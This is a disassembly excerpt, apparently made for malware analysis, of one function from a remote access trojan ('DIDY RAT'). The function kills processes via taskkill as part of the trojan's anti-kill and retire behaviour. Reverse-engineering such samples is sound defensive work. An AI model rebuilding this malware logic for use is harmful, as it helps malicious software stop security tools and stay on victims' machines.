; ============================================================
; FUNCTION: main.killViaTaskkill
; PURPOSE:  kills a process via taskkill (used by retire/anti-kill)
; SOURCE:   minecraft.DONOTRUN (agent77/DIDY RAT)
; ADDR:     0x1404d6840 - 0x1404d6940
; NOTE:     disassembly excerpt for ANALYSIS ONLY.
;           this is NOT a runnable program. do not run it.
; ============================================================

Disassembly of section .text:

00000001404d6840 <.text+0x4d5840>:
   1404d6840:	49 3b 66 10          	cmp    0x10(%r14),%rsp
   1404d6844:	0f 86 ce 00 00 00    	jbe    0x1404d6918
   1404d684a:	55                   	push   %rbp
   1404d684b:	48 89 e5             	mov    %rsp,%rbp
   1404d684e:	48 83 ec 70          	sub    $0x70,%rsp
   1404d6852:	90                   	nop
   1404d6853:	bb 0a 00 00 00       	mov    $0xa,%ebx
   1404d6858:	e8 43 ad b3 ff       	call   0x1400115a0
   1404d685d:	48 c7 44 24 38 02 00 	movq   $0x2,0x38(%rsp)
   1404d6864:	00 00 
   1404d6866:	48 8d 0d fd aa 1e 00 	lea    0x1eaafd(%rip),%rcx        # 0x1406c136a
   1404d686d:	48 89 4c 24 30       	mov    %rcx,0x30(%rsp)
   1404d6872:	48 c7 44 24 48 02 00 	movq   $0x2,0x48(%rsp)
   1404d6879:	00 00 
   1404d687b:	48 8d 0d ea aa 1e 00 	lea    0x1eaaea(%rip),%rcx        # 0x1406c136c
   1404d6882:	48 89 4c 24 40       	mov    %rcx,0x40(%rsp)
   1404d6887:	48 c7 44 24 58 04 00 	movq   $0x4,0x58(%rsp)
   1404d688e:	00 00 
   1404d6890:	48 8d 0d b5 af 1e 00 	lea    0x1eafb5(%rip),%rcx        # 0x1406c184c
   1404d6897:	48 89 4c 24 50       	mov    %rcx,0x50(%rsp)
   1404d689c:	48 89 5c 24 68       	mov    %rbx,0x68(%rsp)
   1404d68a1:	48 89 44 24 60       	mov    %rax,0x60(%rsp)
   1404d68a6:	48 8d 05 a0 ca 1e 00 	lea    0x1ecaa0(%rip),%rax        # 0x1406c334d
   1404d68ad:	bb 08 00 00 00       	mov    $0x8,%ebx
   1404d68b2:	48 8d 4c 24 30       	lea    0x30(%rsp),%rcx
   1404d68b7:	bf 04 00 00 00       	mov    $0x4,%edi
   1404d68bc:	48 89 fe             	mov    %rdi,%rsi
   1404d68bf:	90                   	nop
   1404d68c0:	e8 9b 1c db ff       	call   0x140288560
   1404d68c5:	48 89 44 24 28       	mov    %rax,0x28(%rsp)
   1404d68ca:	48 8d 05 4f eb 1c 00 	lea    0x1ceb4f(%rip),%rax        # 0x1406a5420
   1404d68d1:	e8 4a 81 b4 ff       	call   0x14001ea20
   1404d68d6:	c6 00 01             	movb   $0x1,(%rax)
   1404d68d9:	c7 40 18 00 00 00 08 	movl   $0x8000000,0x18(%rax)
   1404d68e0:	48 8b 4c 24 28       	mov    0x28(%rsp),%rcx
   1404d68e5:	84 01                	test   %al,(%rcx)
   1404d68e7:	83 3d e2 ec 73 00 00 	cmpl   $0x0,0x73ece2(%rip)        # 0x140c155d0
   1404d68ee:	74 13                	je     0x1404d6903
   1404d68f0:	48 8b 91 98 00 00 00 	mov    0x98(%rcx),%rdx
   1404d68f7:	e8 44 07 bb ff       	call   0x140087040
   1404d68fc:	49 89 03             	mov    %rax,(%r11)
   1404d68ff:	49 89 53 08          	mov    %rdx,0x8(%r11)
   1404d6903:	48 89 81 98 00 00 00 	mov    %rax,0x98(%rcx)
   1404d690a:	48 89 c8             	mov    %rcx,%rax
   1404d690d:	e8 ae 31 db ff       	call   0x140289ac0
   1404d6912:	48 83 c4 70          	add    $0x70,%rsp
   1404d6916:	5d                   	pop    %rbp
   1404d6917:	c3                   	ret
   1404d6918:	48 89 44 24 08       	mov    %rax,0x8(%rsp)
   1404d691d:	0f 1f 00             	nopl   (%rax)
   1404d6920:	e8 7b eb ba ff       	call   0x1400854a0
   1404d6925:	48 8b 44 24 08       	mov    0x8(%rsp),%rax
   1404d692a:	e9 11 ff ff ff       	jmp    0x1404d6840
   1404d692f:	cc                   	int3
   1404d6930:	cc                   	int3
   1404d6931:	cc                   	int3
   1404d6932:	cc                   	int3
   1404d6933:	cc                   	int3
   1404d6934:	cc                   	int3
   1404d6935:	cc                   	int3
   1404d6936:	cc                   	int3
   1404d6937:	cc                   	int3
   1404d6938:	cc                   	int3
   1404d6939:	cc                   	int3
   1404d693a:	cc                   	int3
   1404d693b:	cc                   	int3
   1404d693c:	cc                   	int3
   1404d693d:	cc                   	int3
   1404d693e:	cc                   	int3
   1404d693f:	cc                   	int3
